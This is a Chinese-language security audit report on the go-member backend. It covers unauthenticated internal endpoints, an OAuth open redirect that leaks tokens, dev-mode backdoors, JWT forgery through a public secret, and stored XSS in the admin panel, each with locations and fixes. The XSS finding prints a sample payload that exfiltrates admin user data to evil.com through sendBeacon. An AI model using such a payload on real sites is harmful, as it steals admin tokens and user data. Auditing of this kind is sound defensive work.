# go-member 後端安全與架構審計報告

- 審計日期：2026-08-24
- 審計範圍（唯讀）：src/routes/*.ts（19 檔）、src/middleware/、src/services/、src/repositories/、src/db/、src/utils/、src/grpc/、src/app.ts、src/server.ts、src/expiry-cron.ts、.env.example、docker-compose.yaml、Dockerfile、scripts/ci-full.sh
- 審計方式：逐檔全文閱讀（非 grep 猜測）+ 交叉比對文件契約
- 發現統計：**P0 = 0，P1 = 10，P2 = 13，契約/文件漂移 = 7 項**

---

## 一、執行摘要

整體架構品質中上：分層清楚（routes → services → repositories）、錯誤處理統一、Argon2id 參數符合規格、檔案上傳防護（magic bytes + 大小 + 路徑）做得比多數專案好、OAuth auth-code 有一次性/過期/redirect_uri 精確比對。但存在**一組「設計上信任內網、實際上零保護」的內部端點**，以及**多條「非 production 即開放」的開發後門**，是本報告最嚴重的兩大類問題。

三大最嚴重問題：

1. **內部端點（/api/v1/internal/vip-room、/api/v1/internal/quota、gRPC 全部 RPC）完全沒有認證**，任何人只要連得到服務就能讀取任意用戶的 VIP 頻道 invite link（等同直接拿到 VIP 頻道入場券）、操控/耗盡配額、呼叫 gRPC 管理寫入 RPC。
2. **OAuth 回跳參數未驗證 → open redirect + access token 洩漏**：`/api/v1/auth/oauth/:provider?redirect=https://evil.com` 完成登入後，伺服器直接 302 到 evil.com 並把 access token 掛在 URL 上。
3. **開發後門只在 NODE_ENV=production 才關閉，而 NODE_ENV 預設是 development**：mock OAuth 登入（可偽裝任意 email 登入）+ mock-complete 付款（任意訂單標記已收款）在非 production 部署下等於公開，且 docker-compose 內建的 JWT_SECRET 是公開已知值（配合 HS256 fallback 可偽造 token）。

另有一組值得立即處理的高風險項：admin 面板 stored XSS（用戶 displayName 未 escape 直接進 innerHTML，可偷 admin_token）、banned 用戶仍可經 social-auth 重新取得 token、refresh token 可當 access token 用且登出無法撤銷。

---

## 二、P0 嚴重（0 項）

未發現無前提條件、可遠端直接完全接管系統的單一漏洞。但下列 P1 的前三項（內部端點無認證、OAuth token 洩漏、開發後門）在正式部署環境（member.goluck.uk）下屬**準 P0**，建議按 P0 時程處理。

---

## 三、P1 高（10 項）

### P1-1 內部端點完全無認證：VIP invite link 洩漏 + 配額操控 + gRPC 管理寫入
- 檔案:行號
  - `src/routes/vip-room-internal.ts:72-130`（GET /api/v1/internal/vip-room/:userId 與 ?userId=）
  - `src/routes/quota.ts:24-88`（GET/POST /api/v1/internal/quota/*，註解自承「不需登入，完全信任內網」）
  - `src/grpc/server.ts:24-53`、`src/grpc/handlers.ts`（gRPC 無任何 auth interceptor，含 CreateReligion/DeleteMembershipTier 等管理寫入 RPC）
- 證據
  - `vip-room-internal.ts:96-101`：`room: { userId, tier, platform, channelId, inviteLink, status, ... }` — **inviteLink 是 Telegram/Discord 頻道的能力 URL（capability URL），拿到即能加入該 VIP 頻道**
  - `quota.ts` 全部 handler 無 preHandler；`quota.service.ts:60-88` 的 `recordMcpCall` 直接 `redis.incr`，tier 由呼叫方自報
  - `grpc/server.ts` 僅有 TLS（還可 fallback insecure），無 metadata 認證；`server.ts:27` 監聽 `0.0.0.0:${env.GRPC_PORT}`
- 影響
  - 任何能連到服務的來源（正式部署在公網，無 IP allowlist、無 API key）可：查任意 user 的 VIP 頻道連結 → 未付費進 VIP 房；對任意 userId 灌 quota 計數 → 免費會員被 DoS；自報 tier=platinum → 自己繞過配額；gRPC 上直接增刪宗教/會員等級（管理面寫操作）。
- 建議修法
  - 短期：加 internal API key（header `X-Internal-Key`，env 設定，bot/hermes-authz/atlas 各自持 key）；gRPC 加 metadata 認證 interceptor。
  - 中期：internal 端點一律要求 `authenticate`，user 身份由 token 決定（quota 的 userId 禁止呼叫方自選）；vip-room 查詢綁「只能查自己或 hermes-authz 白名單服務」。
  - VIP invite link 屬敏感資料，回應前應驗證呼叫者身份；若 hermes-authz 需要，改由服務間 API key 授權。

### P1-2 OAuth 回跳 open redirect + access token 洩漏
- 檔案:行號
  - `src/routes/oauth-login.ts:120-124`、`172-176`
  - `src/services/oauth-login.service.ts:263`（`redirectAfter: stateData.redirect`）
- 證據
  - 攻擊鏈：`/api/v1/auth/oauth/google?redirect=https://evil.com` → `buildAuthorizeUrl` 把 redirect 存進 state（attacker 可自訂 URL 誘使 victim 點擊）→ 用戶完成 Google 授權 → `oauth-login.ts:121`：`reply.redirect(result.redirectAfter + "?token=" + result.tokens.accessToken + ...)` → **access token 以 query string 送到 evil.com**
  - `redirect` 參數在 service 端**完全沒有白名單/同源驗證**（對比 `src/public/login.html:210-228` 前端反而有 `getSafeRedirect()` 白名單，伺服器端漏了）
- 影響
  - 釣魚連結即可竊取 victim 的 access token（15 分鐘有效，且可立即呼叫全部使用者 API）；token 掛在 URL 上也會進瀏覽器歷史/Referer，擴大洩漏面。
- 建議修法
  - 伺服器端對 redirect 做與前端相同的白名單（同源 path，或固定 `https://atlas.goluck.uk/*`）；白名單外一律回預設 /dashboard。
  - token 不要放 URL query；改用一次性短時 code 換 token，或直接存 localStorage 後同源跳轉。

### P1-3 開發後門：mock OAuth 登入 + mock-complete 付款，僅以 NODE_ENV=production 關閉（預設 development）
- 檔案:行號
  - `src/services/oauth-login.service.ts:271`（`isDevMockEnabled(): process.env.NODE_ENV !== "production"`）
  - `src/routes/oauth-login.ts:128-177`（/api/v1/auth/oauth/mock-* 端點）
  - `src/routes/payments.ts:150-153`（POST /api/v1/payments/mock-complete）
  - `src/config/index.ts:5`（`NODE_ENV` 預設 `"development"`）
- 證據
  - mock callback 接受任意 email 直接建立 status=approved、emailVerified=true 的用戶並發 token（`oauth-login.service.ts:310-336`）
  - `payments.ts:151`：`if (process.env.NODE_ENV === "production") throw ...`；非 production 下**任一登入用戶**可對任意 merchantOrderNo 呼叫 mock-complete → `applyPaidTier` 直接開通會員
- 影響
  - 只要部署時忘了設 NODE_ENV=production（或設成 staging/test），任何人可偽裝任意 email 登入（含 admin email 對應的既有帳號被接管風險）、免費把自己開通成 platinum。
- 建議修法
  - 後門改由**明確的 enable flag** 控制（如 `ENABLE_DEV_MOCKS=true` 且必須同時 NODE_ENV=production 時強制關閉）；config 層禁止預設 development（`NODE_ENV` 無預設值，缺省即拒絕啟動）。
  - mock-complete 至少限「只能完成自己名下的 pending 訂單」並只寫 dev 環境；production 直接 404。

### P1-4 JWT_SECRET 公開已知值 + HS256 fallback → token 偽造；且 docker-compose 未配 RS256 私鑰（部署必壞）
- 檔案:行號
  - `docker-compose.yaml:45`（`JWT_SECRET: your-super-secret-jwt-key-min-32-chars-for-production`）
  - `.env.example:18`（`JWT_SECRET=your-super-secret-jwt-key-min-32-chars`）
  - `src/utils/crypto.ts:171-174`（HS256 fallback 用 `env.JWT_SECRET` 對稱驗證）
  - `src/utils/crypto.ts:64-68`（production 缺 JWT_PRIVATE_KEY 直接 throw）
- 證據
  - `crypto.ts:162-177`：`verifyJwt` 對 header.alg 為 HS256 的 token 用 JWT_SECRET 驗證；而 docker-compose/.env.example 中的 JWT_SECRET 是公開常數，任何看過 repo 的人都能用它簽出合法 token（`alg:HS256, sub:<受害用戶 uuid>`）。
  - 另一面：docker-compose 只設 JWT_SECRET、未設 JWT_PRIVATE_KEY/PATH，而簽章一律走 RS256（`signJwt` 用 RSA 私鑰）→ production 容器第一次登入簽 token 即 throw「JWT_PRIVATE_KEY ... must be set in production」，**照 compose 部署的服務無法簽發 token（登入全壞）**。
- 影響
  - 知道 JWT_SECRET 者可偽造任意用戶的 access token（需知道目標 uuid，uuid 可從部分端點/日誌取得，且對自家帳號偽造可繞過所有用戶層防護來測試）；compose 部署則直接不可用。
- 建議修法
  - 移除 HS256 fallback（或僅在明確 legacy 旗標下啟用）；production 強制 RS256 + 私鑰由 secrets 注入；docker-compose 補 JWT_PRIVATE_KEY 範例並把 JWT_SECRET 改成 `${JWT_SECRET:?必填}`（不留預設值）。

### P1-5 Admin 面板 stored XSS → 竊取 admin_token → 全面接管
- 檔案:行號
  - `src/admin/index.html:2159-2160`（users 表 `${user.email}`、`${user.displayName || '-'}` 未 escape 直接進 innerHTML）
  - 同檔未 escape 處：roles 表 `${role.displayName}`、tiers 表 `${tier.name}`、religions 表 `${religion.displayName}`、oauth clients 表 `${client.name}`、viewUser modal 等（全檔 19 處 innerHTML，僅 orders/platform-bindings 少數欄位用 escapeHtml，見 1753-1760 有 escapeHtml 而 users 表沒有——不一致）
  - `src/app.ts:47-49`：CSP `scriptSrc: ["'self'", "'unsafe-inline'"]` — inline event handler 可執行
- 證據
  - displayName 由用戶自訂（`src/routes/profile.ts:21` 只限長度；`src/routes/applications.ts:17` name 任意字串），admin 打開用戶列表即渲染。payload 例：`<img src=x onerror="fetch('/api/v1/admin/users').then(r=>r.json()).then(d=>navigator.sendBeacon('https://evil.com', JSON.stringify(d)))">`
  - admin 頁把 token 存 localStorage（`admin/index.html:1617` `admin_token`）並自動帶上所有 API 請求 → XSS 直接偷 token。
- 影響
  - 任一註冊用戶（申請流程 name 可含任意字元，見 application.service.ts submit）可對 admin 面板植入 stored XSS → 竊取 admin_token → 讀全部用戶含 password hash、把任意帳號升 admin、確認偽造訂單開通會員。**會員系統最高權限全面淪陷鏈**。
- 建議修法
  - 所有渲染使用者資料的 innerHTML 一律 `escapeHtml()`（或改用 textContent / DOM API 建立節點）；補一條前端 lint 規則禁止未 escape 的模板插值；CSP 移除 `'unsafe-inline'` 改用 nonce/hash（同時修正 /login 注入面）。

### P1-6 banned / suspended 用戶仍可取得有效 token（social-auth 缺檢查 + access token 存活期內可用）
- 檔案:行號
  - `src/services/social-auth.service.ts:149-191`（processOAuthUser 只檢查 `user.deletedAt`，**無 banned / status 檢查**）
  - `src/services/user.service.ts:404-417`（verifyAccessToken 只檢查 deletedAt，**無 banned / status 檢查**）
  - 對照：`user.service.ts:154,211`、`oauth-login.service.ts:250-252` 都有 banned 檢查 → 兩條登入路徑行為不一致
- 證據
  - 已 banned 且 provider=google 的用戶，再次走 `/api/v1/auth/social/google` → `user.provider === provider && providerId 相同` → 直接發新 access + refresh token（無 banned 檢查）。
  - 已 banned 用戶手上既有 access token（15 分鐘內）持續可用：authenticate middleware 只呼叫 `verifyAccessToken`。
- 影響
  - 封鎖（ban/suspend）可被 social login 繞過重新取得合法 token；被封鎖用戶在 token 存活期內持續可呼叫 API（含 /refresh 之前已封鎖，但 access 未封）。
- 建議修法
  - processOAuthUser 補 banned/status 檢查（與 oauth-login.handleCallback 對齊）；`userService.verifyAccessToken` 或 `authenticate` 補 banned/status 檢查（DB 讀取已有，加兩個欄位判斷即可）；ban 時可考慮短期 denylist access token jti。

### P1-7 Refresh token 可當 access token 使用；登出/撤銷無法使 JWT refresh token 失效
- 檔案:行號
  - `src/utils/crypto.ts:160-166`（`verifyJwt(token, _typ)` — `_typ` 未使用，無 token type claim 檢查）
  - `src/services/user.service.ts:404-417`（verifyAccessToken 只驗簽章 + sub 存在 + 用戶未刪除，**不查 sessions 表**）
  - `src/routes/oauth.ts:111-118`、`oauth.service.ts:143-152`（refresh token 為 7 天 JWT，hash 存入 sessions）
- 證據
  - `createRefreshToken` 簽的是 `{sub}` RS256 JWT（7 天）；把這個 JWT 直接放 `Authorization: Bearer` 當 access token 送 → `verifyAccessToken` 通過（payload.sub 有效、用戶存在）→ **7 天內可當 access token 用**，15 分鐘過期機制形同虛設。
  - logout / revoke 只刪 sessions 列（user.service.ts:238-246、oauth.service.ts:158-166），而 verifyAccessToken 不查 sessions → **登出後 stolen refresh token 依然可當 access token 使用滿 7 天**。
- 影響
  - refresh token 外洩（localStorage XSS、日誌、referrer）＝ 7 天完整 API 存取權，且用戶登出無法撤銷。
- 建議修法
  - JWT 加入 `typ: "access"|"refresh"` claim，verify 時依用途檢查（access 拒絕 refresh typ）；或 access 驗證改為查 sessions/Redis 活性。
  - 登出/撤銷時把 refresh token 的 jti 放入 Redis denylist 並在 verify 時檢查。

### P1-8 OAuth 授權端點（/oauth/authorize）無法完成流程且無任何登入態（redirect 到不存在的 /auth/login）
- 檔案:行號
  - `src/routes/oauth.ts:37-44`
  - `src/app.ts:104-172`（路由清單中無 /auth/login；只有 /login）
- 證據
  - `/oauth/authorize` 沒有 `authenticate` preHandler，`(request as any).user?.userId` 永遠 undefined → 永遠 `reply.redirect('/auth/login?...')`，而 `/auth/login` 不存在（404）。
  - 即使補上登入態，目前也沒有 session cookie 機制可綁定 authorize 請求（前端只用 localStorage token），state 僅被 echo 不做服務端綁定 → 一旦接上即缺 CSRF/會話綁定防護。
- 影響
  - OAuth 2.0 Authorization Code Flow（契約核心，/.well-known/openid-configuration 已宣告）實際不可用；修復時若直接補 authenticate，會引入 login CSRF 與 code 注入面。
- 建議修法
  - 先補 `/auth/login` 或把 redirect 指到 `/login?redirect=...`；authorize 前要求 cookie session 並綁定 state（OAuth state 由伺服器產生、存 session、callback 驗證）；加 PKCE 支援。

### P1-9 配額計數非原子 + tier 由呼叫方自報 → 配額繞過/超賣
- 檔案:行號
  - `src/services/quota.service.ts:60-88`（recordMcpCall：先 get 再 incr，非原子）
  - `src/routes/quota.ts:24-88`（tier 為 query/body 參數，服務端不查 DB 驗證）
- 證據
  - `recordMcpCall` 兩步（`getMcpQuota` → `multi.incr`），並發 N 個請求可同時通過 `used >= limit` 檢查 → 實際使用超過配額。
  - 呼叫方直接送 `tier=platinum`（limit=Infinity）→ 永遠 allowed（`quota.service.ts:62-66`），**free 用戶可自行繞過 20 次/日限制**（配合 P1-1 無認證更是完全開放）。
- 影響
  - 配額商業邏輯可被繞過/耗盡；並發下計數失真。
- 建議修法
  - tier 一律由伺服器從 DB（或 gRPC GetMembership）解析，不接受呼叫方輸入；計數用 Redis Lua script 原子化（INCR + 檢查）。

### P1-10 Admin 用戶明細端點洩漏 passwordHash / 驗證 token
- 檔案:行號
  - `src/routes/admin.ts:190-201`（`db.select().from(users)` + `...userData` 全欄位展開回傳）
- 證據
  - `GET /api/v1/admin/users/:id` 回傳 `passwordHash`、`verificationToken`、`resetToken`、`loginAttempts`、`bannedBy` 等敏感欄位；admin 前端（viewUser modal）並不需要這些。
- 影響
  - admin 端點洩漏 Argon2 hash 與 email token（若 admin 帳號被 XSS（見 P1-5）或畫面被截圖/分享，這些值直接外流）；違反最小揭露原則。
- 建議修法
  - select 白名單欄位；passwordHash / 各 token 欄位永不回傳（含 admin 端點）。

---

## 四、P2 中低（13 項）

### P2-1 帳號列舉（register/applications 差異回應 + forgot-password 無 rate limit）
- `src/routes/auth.ts:35-38`（register 回 EMAIL_ALREADY_EXISTS）、`src/routes/applications.ts`、`src/routes/auth.ts:50-56`（forgot-password 無任何 rate limit）
- 影響：可大量枚舉註冊過的 email；forgot-password 可對單一 email 塞爆信件（SMTP 濫用）。
- 建議：register 與 forgot-password 套 per-IP + per-email rate limit；register 衝突回應可考慮統一訊息。

### P2-2 登入防暴力僅 per-email（5/min），無 per-IP 全域登入限制
- `src/middleware/rate-limit.ts:21-32`、`src/services/user.service.ts:127-133`
- 影響：分散式（多 email、單 IP）或單 email 低頻（每 70 秒一次）暴力破解不受 5/min 限制；global 60/min/IP 只擋單一來源高頻。
- 建議：登入端點加 per-IP 上限（如 30/min）+ 失敗次數門檻後鎖 IP（Redis）。

### P2-3 OAuth 無 PKCE / nonce；social-auth 無 state 綁定（login CSRF 面）
- `src/routes/oauth.ts`、`src/services/oauth.service.ts`、`src/services/social-auth.service.ts:20-56`、`src/routes/social-auth.ts`
- 影響：public client 場景缺 PKCE 時授權碼可被攔截；social-auth 的 code+redirectUri 由前端直送，無 state/nonce 驗證，存在 login CSRF / code 重用風險（實際利用受限於 code 單次性與 provider 端 redirect_uri 綁定）。
- 建議：authorization code flow 全面加 PKCE（RFC 7636）；social-auth 加 state 參數綁定並驗證。

### P2-4 Google OAuth 未檢查 email_verified
- `src/services/oauth-login.service.ts:145-166`（讀了 `email_verified` 但沒判斷）、`src/services/social-auth.service.ts:105-124`（v2 userinfo 連欄位都沒取）
- 影響：攻擊者持「未驗證 email」的 Google 帳號時，若 email 與既有用戶相同，OAuth 登入可能綁定/覆寫既有帳號（配合 linkProvider 設 emailVerified=true 更危險）。
- 建議：email_verified !== true 時拒絕登入/綁定；帳號綁定改為「先驗證 email 歸屬」或禁止以 email 自動 link OAuth。

### P2-5 Token 存放 localStorage + token 進 URL query
- `src/public/login.html:220`、`src/public/dashboard.html:748-750`（go_member_refresh）、`src/routes/oauth-login.ts:121-122`（?token=）、`src/public/apply-success.html:74-80`
- 影響：任何 XSS 即可竊取 refresh token（7 天）；URL query 洩漏進歷史/Referer/伺服器日誌。
- 建議：access token 可暫存 memory；refresh token 改 httpOnly Secure SameSite=Lax cookie（配 CSRF token）；移除 URL query 傳 token。

### P2-6 平台綁定劫持/搶綁：任意登入用戶可綁任意 platformUserId
- `src/routes/platforms.ts:58-89`（POST /api/v1/platforms/bind 直接接受 platform+platformUserId）
- 影響：攻擊者可預先綁定 victim 的 Telegram/Discord id（UNIQUE(platform, platform_user_id) 讓 victim 無法再綁）→ 阻斷 victim 的 VIP 綁定；若權限判定以平台 id 反查（gRPC GetMembershipByPlatform），可能誤配權限。
- 建議：綁定一律走一次性 bind-token 流程（bot 驗證該平台帳號確實由用戶控制）；此端點限 bot 服務（API key）使用。

### P2-7 付款回調/人工確認的並發 race（雙重開通）與金額未核對
- `src/routes/payments.ts:110-135`（newebpay-notify：update 無條件、`status !== "paid"` 檢查與 update 非原子）、`src/routes/admin.ts:309-324`（confirm 相同模式）、`payments.service.ts:177-190`（verifyNotify 未比對 Amt/MerchantID 與訂單）
- 影響：並發兩次 notify/confirm 可重複 applyPaidTier（會員期疊加雙倍）；TradeInfo 金額與訂單不一致不會被發現（簽章正確但內容被篡改的極端情境）。
- 建議：`UPDATE orders SET status='paid' WHERE id=? AND status='pending'` 條件更新 + rowCount 判斷；notify 比對 Amt/MerchantID/TradeNo 與 DB 訂單。

### P2-8 郵件 HTML 注入（admin 通知信含未 escape 的用戶輸入）
- `src/services/email.service.ts:108-140`（sendApplicationSubmittedEmail 直接內插 applicantEmail/phone/name 進 HTML）、`sendApplicationRejectedEmail`（reason 內插）
- 影響：申請人可在寄給 admin 的通知信內注入 HTML/釣魚連結（如假「審核通過」連結）；雖非 XSS（admin 開的是 email client），仍是社交工程面。
- 建議：所有動態值進 HTML 前 escape（或一律用 text 版）。

### P2-9 newebpay-notify 硬編碼 30 天、忽略 cycle；mock-complete 同問題
- `src/routes/payments.ts:123`（`paidAt + 30*24*60*60*1000`，yearly 訂單的 order.tierExpiresAt 只記 30 天，與 applyPaidTier 的 365 天不一致）
- 影響：訂單記錄與實際開通期間不一致（對帳/報表失真）。
- 建議：沿用 `CYCLE_DAYS[cycle]` 計算。

### P2-10 CSP 過寬（'unsafe-inline'）＋ helmet 部分設定為 null
- `src/app.ts:47-56`（scriptSrc/styleSrc 含 'unsafe-inline'、`upgradeInsecureRequests: null`）
- 影響：弱化 XSS 的瀏覽器端防禦層（與 P1-5 疊加）。
- 建議：scriptSrc 改 nonce 或 hash；移除 scriptSrcAttr 'unsafe-inline'；確認 upgradeInsecureRequests 於 HTTPS 部署開啟。

### P2-11 反向代理後 rate limit 失效（無 trustProxy）
- `src/app.ts:22`（Fastify 未設 trustProxy）、`src/middleware/rate-limit.ts:13`（keyGenerator: request.ip）
- 影響：正式部署在 cloudflare/nginx 之後時，所有用戶共享代理 IP 的 60/min bucket → 全站 rate limit 形同單一共享額度（誤傷或失效）。
- 建議：依部署設定 `trustProxy: 1` 並以 X-Forwarded-For 取真實 IP；或把 keyGenerator 改為 proxy 已知欄位。

### P2-12 管理操作無 audit log；admin 可自行升權無二次驗證
- `src/routes/admin.ts`（ban/unban/patch/confirm 均無操作日誌）、`PATCH /users/:id` 可改 role=admin
- 影響：出事無法回溯「誰在何時改了什麼」；admin 帳號被竊/被 XSS 時無痕跡。
- 建議：新增 admin_audit_logs 表（actor、action、target、before/after、ip）；role 變更與訂單確認記錄強制寫入。

### P2-13 docker-compose 基礎設施零密碼綁 0.0.0.0
- `docker-compose.yaml:6-18`（postgres/redis ports 全介面綁定、postgres 密碼 postgres、redis 無密碼無 requirepass）
- 影響：若部署機有公網/Tailscale 暴露，5432/6379 直接裸露（Redis 可被寫入 rate limit/配額 key；PG 可被 dump）。
- 建議：`127.0.0.1:5432:5432` 綁定本機；redis 加 requirepass 並在 DATABASE_URL/REDIS_URL 帶密碼；正式環境不經 docker-compose 暴露 DB。

---

## 五、契約/文件漂移清單（7 項）

| # | 文件聲稱 | 實際狀態 | 位置 |
|---|---------|---------|------|
| 1 | `contracts/openapi/member-zenith.yaml` 為 API 契約 | **不存在**（contracts/ 只有 proto/ 與 HANDOFF.md） | AGENTS.md「相關文檔」、契約優先開發章節 |
| 2 | `scripts/sync-contracts.sh` 同步中央契約 | **不存在**（scripts/ 無此檔；只有 sync-tier-permissions.sh / sync-settings-to-iMac.sh） | AGENTS.md「正確做法」 |
| 3 | 從 `.env.ports` 環境變數讀取端口 | config 完全不讀 .env.ports；SSOT 在 src/config/index.ts（檔內自註 STALE） | AGENTS.md vs `.env.ports:5-9` |
| 4 | `MEMBER_GRPC_PORT=50059` | 實際 gRPC 監聽 **50058**（src/config/index.ts:9 `GRPC_PORT` default 50058；.env.ports 自註為 5 月錯誤值） | `.env.ports:9` vs `src/config/index.ts:9` |
| 5 | `contracts/runtime/ports.env` 端口配置 | 不存在（只有根目錄 .env.ports） | AGENTS.md |
| 6 | `contracts/CONTRACTS_GOVERNANCE.md`、`contracts/TASK-BOARD.md` | 不存在 | AGENTS.md「相關文檔」 |
| 7 | docker-compose 部署可運行（NODE_ENV=production） | 缺 JWT_PRIVATE_KEY → 首次簽 token 即 throw；JWT_SECRET 為公開預設值 | docker-compose.yaml:40-52 vs crypto.ts:64-68 |

補充漂移：`src/routes/membership.ts:12-23` 的 TIER_PERMISSIONS 標註「歷史副本」，SSOT 在 hermes-authz（fixtures/tier-permissions.json）——已用 CI（ssot-check.yml）護欄，但 code 內仍有第二份 hardcode，屬已知設計債務；`email.service.ts` 宣稱的 72h/1h 過期與 repository 實作一致（無漂移）。

---

## 六、優點（做得好的地方）

1. **檔案上傳防護完整**（`src/routes/admin-logos.ts`）：multipart 限制 + preservePath=false + 檔名路徑字元檢查 + MIME 白名單 + **magic bytes 實測**（不信任 client MIME）+ 2MB 逐 chunk 限制（含 busboy backstop 413）+ advisory lock 序列化 active slot + 刪檔前 `isInsideLogosDir` 白名單。同類專案少見的嚴謹度。
2. **Argon2id 參數符合 AGENTS.md 規格**（memory=65536、iterations=3、parallelism=4，`crypto.ts:11-16`），OAuth client secret 也用 Argon2 hash 儲存（`oauth.repository.ts:18-21`）。
3. **OAuth auth-code 綁定完整**：code 一次性（used flag + 過期檢查 + clientId/redirectUri 精確比對，`oauth.service.ts:92-120`）；client secret 不落明文 DB。
4. **bind token 設計良好**（`bind-token.service.ts`）：24 bytes random、5 分鐘 TTL、Redis MULTI 原子一次性兌換。
5. **錯誤處理統一**：AppError 集中轉 JSON，production 隱藏 500 細節（`app.ts:70-91`）；登入/forgot-password 回覆已做帳號列舉防護（統一訊息）。
6. **refresh token rotation**：換發即刪舊 session（`user.service.ts:203-231`）；重放舊 token 因 hash 已刪而失效。
7. **JWT 架構方向正確**：RS256 + JWKS 公鑰端點（/.well-known/jwks.json），production 強制要求私鑰配置（除 P1-4 的 fallback/compose 問題外）。
8. **申請白名單**（APPROVED_EMAILS）與 7 天試用期等商業護欄設計清楚；gRPC/權限解析一律從 DB 即時解析 tier（不信任 JWT claim）。
9. **內部一致性工具**：ssot-check.yml / ci-full.sh 對 proto、tier-permissions、quota anchor 做漂移檢查——契約治理意識明顯高於平均。

---

*報告結束。所有發現基於 commit 時點 repo 內容；建議修復順序：P1-1 → P1-2 → P1-3 → P1-5 → P1-4 → 其餘 P1 → P2。*
